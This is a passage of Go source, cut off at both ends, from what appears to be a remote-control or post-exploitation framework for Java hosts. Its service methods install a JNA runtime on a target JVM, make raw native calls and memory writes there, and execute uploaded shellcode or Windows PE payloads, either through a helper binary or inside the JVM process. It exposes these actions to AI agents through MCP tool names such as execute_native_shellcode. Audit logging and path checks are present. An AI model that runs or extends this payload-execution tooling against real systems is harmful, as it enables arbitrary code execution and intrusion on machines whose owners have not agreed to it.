	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JNA runtime action denied", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	started := time.Now()
	var resp *session.PluginExecResponse

	if sub, ok := strings.CutPrefix(action, "bridge_"); ok {
		subArgs := map[string]any{}
		applyAllowedRootsArg(subArgs, allowedRoots)
		if in.ToolID != "" {
			subArgs["tool_id"] = []byte(in.ToolID)
		} else {
			subArgs["tool_id"] = []byte("jna")
		}
		if in.ConsumerID != "" {
			subArgs["consumer_id"] = []byte(in.ConsumerID)
		}
		if in.LeaseID != "" {
			subArgs["lease_id"] = []byte(in.LeaseID)
		}
		if in.ToolAction != "" {
			subArgs["tool_action"] = []byte(in.ToolAction)
		}
		if len(in.CallArgs) > 0 || len(allowedRoots) > 0 {
			callArgsCopy := make(map[string]any, len(in.CallArgs)+1)
			maps.Copy(callArgsCopy, in.CallArgs)
			if len(allowedRoots) > 0 {
				callArgsCopy["allowed_roots"] = strings.Join(allowedRoots, "\n")
			}
			if len(callArgsCopy) > 0 {
				subArgs["call_args"] = toNTLVMap(callArgsCopy)
			}
		}
		resp, err = s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
			"action":     []byte("tools_bridge"),
			"sub_action": []byte(sub),
			"sub_args":   subArgs,
		}, 15000)
	} else {
		layerArgs := map[string]any{"action": []byte(action)}
		applyAllowedRootsArg(layerArgs, allowedRoots)
		if action == "install" {
			if len(allowedRoots) > 0 {
				statusArgs := map[string]any{"action": []byte("status")}
				applyAllowedRootsArg(statusArgs, allowedRoots)
				if stResp, stErr := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, statusArgs, 10000); stErr == nil && stResp != nil && stResp.OK {
					sm := ntlvStringMap(stResp.Data)
					if sm["installed"] == "1" {
						if existingDir := firstNonEmpty(sm["extract_dir"], sm["staging_dir"]); existingDir != "" {
							if cerr := javaexec.CheckAllowedRoots(existingDir, allowedRoots); cerr != nil {
								s.logActivityWithDetails(ctx, actor, actName, site.ID, existingDir, "deny", "path_not_allowed", &store.ActivityDetails{
									Summary:    "Existing JNA installation is outside allowed_roots",
									TargetPath: existingDir,
									Params:     map[string]any{"action": action, "existing_dir": existingDir},
									AuthScope:  authScope,
									Result:     map[string]any{"error_code": "path_not_allowed", "error_message": cerr.Error()},
									HighRisk:   true,
								})
								return nil, cerr
							}
						}
					}
				}
			}
			probe, perr := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
			if perr != nil {
				code := errorCodeOf(perr)
				s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, action), decisionForJavaExecCode(code), code, &store.ActivityDetails{
					Summary:   "JNA runtime target probe failed",
					Params:    map[string]any{"action": action, "staging_path": in.StagingPath},
					AuthScope: authScope,
					Result:    errorResultDetails(perr),
					HighRisk:  true,
				})
				return nil, perr
			}
			jarBytes, platID, _, jerr := assets.ResolveSlimJNAJar(probe["os_name"], probe["os_arch"])
			if jerr != nil {
				uerr := &javaexec.Error{Code: "unsupported_platform", Message: jerr.Error()}
				s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "allow", uerr.Code, &store.ActivityDetails{
					Summary:   "JNA runtime platform unsupported",
					Params:    map[string]any{"action": action, "os_name": probe["os_name"], "os_arch": probe["os_arch"]},
					AuthScope: authScope,
					Result:    errorResultDetails(uerr),
					HighRisk:  true,
				})
				return nil, uerr
			}
			trace.add("artifact", "info", "Resolved slimmed JNA JAR for target platform", map[string]any{"platform_id": platID, "size_bytes": len(jarBytes)})
			if len(jarBytes) > javaexec.MaxJARInlineBytes {
				uid, uerr := s.uploadChunkedToHost(reqCtx, site, keys, pc, "jna", jarBytes, 20000)
				if uerr != nil {
					s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "allow", errorCodeOf(uerr), &store.ActivityDetails{
						Summary:   "JNA runtime chunked upload failed",
						Params:    map[string]any{"action": action},
						AuthScope: authScope,
						Result:    errorResultDetails(uerr),
						HighRisk:  true,
					})
					return nil, uerr
				}
				layerArgs["upload_id"] = []byte(uid)
			} else {
				layerArgs["jna_jar_bytes"] = jarBytes
			}
			layerArgs["platform_id"] = []byte(platID)
			if strings.TrimSpace(in.StagingPath) != "" {
				layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
			} else if probe["staging_dir"] != "" {
				layerArgs["staging_dir"] = []byte(probe["staging_dir"])
			}
		} else if action == "uninstall" && in.Force {
			layerArgs["force"] = []byte("1")
		}
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, layerArgs, 30000)
	}
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA runtime RPC failed",
			Params:    map[string]any{"action": action, "force": in.Force},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jna_runtime_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJNA,
		Action:        action,
		Source:        actorSource(actor, "manage_java_jna_tool"),
		PluginID:      javaexec.JNAPluginID,
		LayerID:       javaexec.JNAAdapterLayerID,
		PluginVer:     javaexec.JNAPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(m["platform_id"], in.LeaseID, action),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	if action != "status" && action != "bridge_status" && action != "bridge_has" {
		s.persistJavaExecHistory(site.ID, env, map[string]any{"action": action, "force": in.Force, "staging_path": in.StagingPath})
	}
	s.logActivityWithDetails(ctx, actor, actName, site.ID, action, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "JNA runtime action " + action, Params: map[string]any{"action": action, "force": in.Force}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) InvokeJavaJNANative(ctx context.Context, actor Actor, siteID string, in JavaJNANativeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	actName := "java.code_exec.native_library"
	if actor.Type == "mcp" {
		actName = "mcp.invoke_java_native"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA native action rejected",
			Params:    map[string]any{"action": action},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	if action == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "action is required"}
	}
	trace := newPluginRunTrace()
	layerArgs := map[string]any{"action": []byte(action)}
	applyAllowedRootsArg(layerArgs, allowedRootsFromScope(authScope))
	if in.Library != "" {
		layerArgs["library"] = []byte(in.Library)
	}
	if in.LibID != "" {
		layerArgs["lib_id"] = []byte(in.LibID)
	}
	if in.Symbol != "" {
		layerArgs["symbol"] = []byte(in.Symbol)
	}
	if in.CallFlags != 0 {
		layerArgs["call_flags"] = []byte(strconv.Itoa(in.CallFlags))
	}
	if in.FnID != "" {
		layerArgs["fn_id"] = []byte(in.FnID)
	}
	if in.ReturnType != "" {
		layerArgs["return_type"] = []byte(in.ReturnType)
	}
	if in.ReturnLength > 0 {
		layerArgs["return_length"] = []byte(strconv.Itoa(in.ReturnLength))
	}
	if in.CaptureLastError {
		layerArgs["capture_last_error"] = []byte("1")
	}
	if len(in.NativeArgs) > 0 {
		arr := make([]any, len(in.NativeArgs))
		for i, a := range in.NativeArgs {
			arr[i] = map[string]any{
				"type":  []byte(a.Type),
				"value": []byte(fmt.Sprint(a.Value)),
			}
		}
		layerArgs["native_args"] = arr
	}
	if in.Size > 0 {
		layerArgs["size"] = []byte(strconv.FormatInt(in.Size, 10))
	}
	if in.Wide {
		layerArgs["wide"] = []byte("1")
	}
	if in.Value != "" {
		layerArgs["value"] = []byte(in.Value)
	}
	if in.HandleID != "" {
		layerArgs["handle_id"] = []byte(in.HandleID)
	}
	if in.MemID != "" {
		layerArgs["mem_id"] = []byte(in.MemID)
	}
	if in.StrID != "" {
		layerArgs["str_id"] = []byte(in.StrID)
	}
	if in.Address != "" {
		layerArgs["address"] = []byte(in.Address)
	}
	if in.Offset != 0 {
		layerArgs["offset"] = []byte(strconv.FormatInt(in.Offset, 10))
	}
	if in.Length > 0 {
		layerArgs["length"] = []byte(strconv.Itoa(in.Length))
	}
	if in.DataB64 != "" {
		raw, _, err := javaexec.DecodeClassBytes(in.DataB64, "", javaexec.MaxJNASingleAllocBytes)
		if err != nil {
			return nil, err
		}
		layerArgs["data"] = raw
	} else if in.Hex != "" {
		layerArgs["hex"] = []byte(in.Hex)
	}

	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JNA native action denied", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, layerArgs, 30000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, action, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA native RPC failed",
			Params:    map[string]any{"action": action, "library": in.Library},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jna_native_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	target := firstNonEmpty(in.Symbol, in.Library, in.FnID, in.LibID, in.MemID, in.StrID, in.HandleID, action)
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJNA,
		Action:        action,
		Source:        actorSource(actor, "invoke_java_native"),
		PluginID:      javaexec.JNAPluginID,
		LayerID:       javaexec.JNAAdapterLayerID,
		PluginVer:     javaexec.JNAPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: target,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	if action != "list_handles" {
		s.persistJavaExecHistory(call.site.ID, env, map[string]any{"action": action, "target": target, "return_type": in.ReturnType})
	}
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "JNA native " + action + " on " + target, Params: map[string]any{"action": action, "target": target}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

// ==================== Phase 4: native.loader Service Methods ====================

func (s *Service) ProbeNativeLoader(ctx context.Context, actor Actor, siteID string, in JavaNativeProbeInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_probe"
	if actor.Type == "mcp" {
		actName = "mcp.inspect_java_code_exec"
	}
	trace := newPluginRunTrace()
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecRead, nil)
	params := map[string]any{"staging_path": in.StagingPath, "verify_helper": in.VerifyHelper}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.StagingPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native probe rejected",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.StagingPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native probe denied", Params: params, AuthScope: authScope, Result: errorResultDetails(err)})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		code := errorCodeOf(err)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.StagingPath, decisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary:   "Native probe platform check failed",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], "")
	layerArgs := map[string]any{"action": []byte("native_probe")}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if in.VerifyHelper && herr == nil {
		layerArgs["verify_helper"] = []byte("1")
		layerArgs["helper_bytes"] = helperBin
		layerArgs["helper_sha256"] = []byte(helperSHA)
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, 20000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.StagingPath, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native probe RPC failed",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	outData := map[string]any{}
	maps.Copy(outData, resp.Data)
	outData["helper_available"] = herr == nil
	outData["helper_platform_id"] = platID
	outData["helper_sha256_embedded"] = helperSHA
	if herr != nil {
		outData["helper_unavailable_reason"] = herr.Error()
	}
	outData["jna_status"] = probe["jna_status"]
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "native_probe_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "probe",
		Source:        actorSource(actor, "inspect_java_code_exec"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       javaexec.NativeHelperID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: platID,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          outData,
		Logs:          trace.logs(),
	}
	s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, platID), decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary:   "Probed isolated native loader (" + firstNonEmpty(platID, "unknown") + ")",
		Params:    params,
		AuthScope: authScope,
		Result:    map[string]any{"status": status, "platform_id": platID, "helper_available": herr == nil, "error_code": errCode},
	})
	return env, nil
}

func (s *Service) ExecuteNativeShellcode(ctx context.Context, actor Actor, siteID string, in JavaNativeShellcodeInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_shellcode"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native payload execution rejected",
			Params:    map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	mode := strings.ToLower(strings.TrimSpace(in.ExecutionMode))
	if mode == "" {
		mode = "helper"
	}
	if mode != "helper" && mode != "in_process" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "execution_mode must be 'helper' or 'in_process'"}
	}
	if mode == "in_process" && !in.ConfirmInProcess {
		return nil, &javaexec.Error{Code: "confirmation_required", Message: "in_process shellcode requires confirm_in_process=true (runs inside target JVM process and can crash JVM)"}
	}
	declOS, declArch, declBits := javaexec.NormalizePlatformTriple(in.DeclaredOS, in.DeclaredArch, in.DeclaredBits)
	if declOS == "" || declArch == "" || declBits == "" {
		return nil, &javaexec.Error{Code: "platform_mismatch", Message: "declared_os, declared_arch, and declared_bits are required"}
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	var err error
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
	}

	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		code := errorCodeOf(err)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, in.PayloadPath), decisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary:   "Native payload target probe failed",
			Params:    map[string]any{"execution_mode": mode, "staging_path": in.StagingPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	tgtOS, tgtArch, tgtBits := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != declOS || tgtArch != declArch || tgtBits != declBits {
		merr := &javaexec.Error{
			Code:    "platform_mismatch",
			Message: fmt.Sprintf("declared platform %s/%s/%s does not match target %s/%s/%s", declOS, declArch, declBits, tgtOS, tgtArch, tgtBits),
		}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", merr.Code, &store.ActivityDetails{
			Summary:   "Native payload platform mismatch",
			Params:    map[string]any{"declared_os": declOS, "declared_arch": declArch, "declared_bits": declBits},
			AuthScope: authScope,
			Result:    errorResultDetails(merr),
			HighRisk:  true,
		})
		return nil, merr
	}

	started := time.Now()
	var resp *session.PluginExecResponse
	layerID := javaexec.NativeHelperID
	if mode == "in_process" {
		layerID = javaexec.JNAAdapterLayerID
		if len(payload) == 0 {
			return nil, &javaexec.Error{Code: "invalid_argument", Message: "in_process mode requires inline payload_b64 or payload_hex"}
		}
		if probe["jna_status"] != "installed" {
			if _, ierr := s.ManageJavaJNATool(reqCtx, actor, site.ID, JavaJNARuntimeInput{
				Action:      "install",
				StagingPath: firstNonEmpty(strings.TrimSpace(in.StagingPath), probe["staging_dir"]),
			}); ierr != nil {
				return nil, ierr
			}
		}
		inProcArgs := map[string]any{
			"action":       []byte("exec_in_process_shellcode"),
			"payload":      payload,
			"entry_offset": []byte(strconv.Itoa(in.EntryOffset)),
		}
		applyAllowedRootsArg(inProcArgs, allowedRoots)
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, inProcArgs, timeoutMS+4000)
	} else {
		helperBin, _, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], "")
		if herr != nil {
			nerr := &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
			s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", nerr.Code, &store.ActivityDetails{
				Summary:   "Native helper binary unavailable",
				Params:    map[string]any{"execution_mode": mode},
				AuthScope: authScope,
				Result:    errorResultDetails(nerr),
				HighRisk:  true,
			})
			return nil, nerr
		}
		layerArgs := map[string]any{
			"action":        []byte("exec_shellcode"),
			"declared_os":   []byte(declOS),
			"declared_arch": []byte(declArch),
			"declared_bits": []byte(declBits),
			"entry_offset":  []byte(strconv.Itoa(in.EntryOffset)),
			"timeout_ms":    []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
			"helper_bytes":  helperBin,
			"helper_sha256": []byte(helperSHA),
		}
		applyAllowedRootsArg(layerArgs, allowedRoots)
		if strings.TrimSpace(in.StagingPath) != "" {
			layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
		} else if probe["staging_dir"] != "" {
			layerArgs["staging_dir"] = []byte(probe["staging_dir"])
		}
		if strings.TrimSpace(in.PayloadPath) != "" {
			layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
		} else {
			layerArgs["payload"] = payload
		}
		if in.ArgText != "" {
			layerArgs["arg_text"] = []byte(in.ArgText)
		}
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, timeoutMS+6000)
	}
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native payload execution RPC failed",
			Params:    map[string]any{"execution_mode": mode, "payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "native_exec_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"execution_mode": mode, "declared_os": declOS, "declared_arch": declArch, "declared_bits": declBits, "payload_path": in.PayloadPath, "payload_len": len(payload)}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "shellcode",
		Source:        actorSource(actor, "execute_native_shellcode"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       layerID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: fmt.Sprintf("%s (%s/%s-%s)", mode, declOS, declArch, declBits),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, env.TargetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed native shellcode (" + mode + ")", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "crashed": m["crashed"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) ExecuteNativePE(ctx context.Context, actor Actor, siteID string, in JavaNativePEInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_pe"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native PE execution rejected",
			Params:    map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	var peArch string
	var err error
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
		peArch, err = javaexec.DetectPEMachine(payload)
		if err != nil {
			return nil, err
		}
	}
	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		code := errorCodeOf(err)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, in.PayloadPath), decisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary:   "Native PE target probe failed",
			Params:    map[string]any{"payload_path": in.PayloadPath, "staging_path": in.StagingPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	tgtOS, _, _ := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != "windows" {
		uerr := &javaexec.Error{Code: "unsupported_platform", Message: fmt.Sprintf("Windows PE execution requires a Windows target JVM (detected: %s)", tgtOS)}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", uerr.Code, &store.ActivityDetails{
			Summary:   "Windows PE rejected on non-Windows target",
			Params:    map[string]any{"target_os": tgtOS, "payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(uerr),
			HighRisk:  true,
		})
		return nil, uerr
	}
	if peArch == "" && strings.TrimSpace(in.PayloadPath) != "" {
		inspArgs := map[string]any{
			"action":       []byte("inspect_pe_file"),
			"payload_path": []byte(strings.TrimSpace(in.PayloadPath)),
		}
		applyAllowedRootsArg(inspArgs, allowedRoots)
		inspResp, ierr := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, inspArgs, 15000)
		if ierr != nil {
			s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", errorCodeOf(ierr), &store.ActivityDetails{
				Summary:   "Remote PE inspection RPC failed",
				Params:    map[string]any{"payload_path": in.PayloadPath},
				AuthScope: authScope,
				Result:    errorResultDetails(ierr),
				HighRisk:  true,
			})
			return nil, ierr
		}
		im := ntlvStringMap(inspResp.Data)
		if !inspResp.OK || im["ok"] == "0" {
			perr := &javaexec.Error{
				Code:    firstNonEmpty(inspResp.ErrorCode, im["error_code"], "invalid_payload"),
				Message: firstNonEmpty(inspResp.ErrorMessage, im["error_message"], "failed to inspect remote PE header"),
			}
			s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, decisionForJavaExecCode(perr.Code), perr.Code, &store.ActivityDetails{
				Summary:   "Remote PE inspection rejected",
				Params:    map[string]any{"payload_path": in.PayloadPath},
				AuthScope: authScope,
				Result:    errorResultDetails(perr),
				HighRisk:  true,
			})
			return nil, perr
		}
		peArch = strings.TrimSpace(im["pe_arch"])
	}
	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], peArch)
	if herr != nil {
		nerr := &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", nerr.Code, &store.ActivityDetails{
			Summary:   "Windows native helper unavailable",
			Params:    map[string]any{"pe_arch": peArch},
			AuthScope: authScope,
			Result:    errorResultDetails(nerr),
			HighRisk:  true,
		})
		return nil, nerr
	}
	layerArgs := map[string]any{
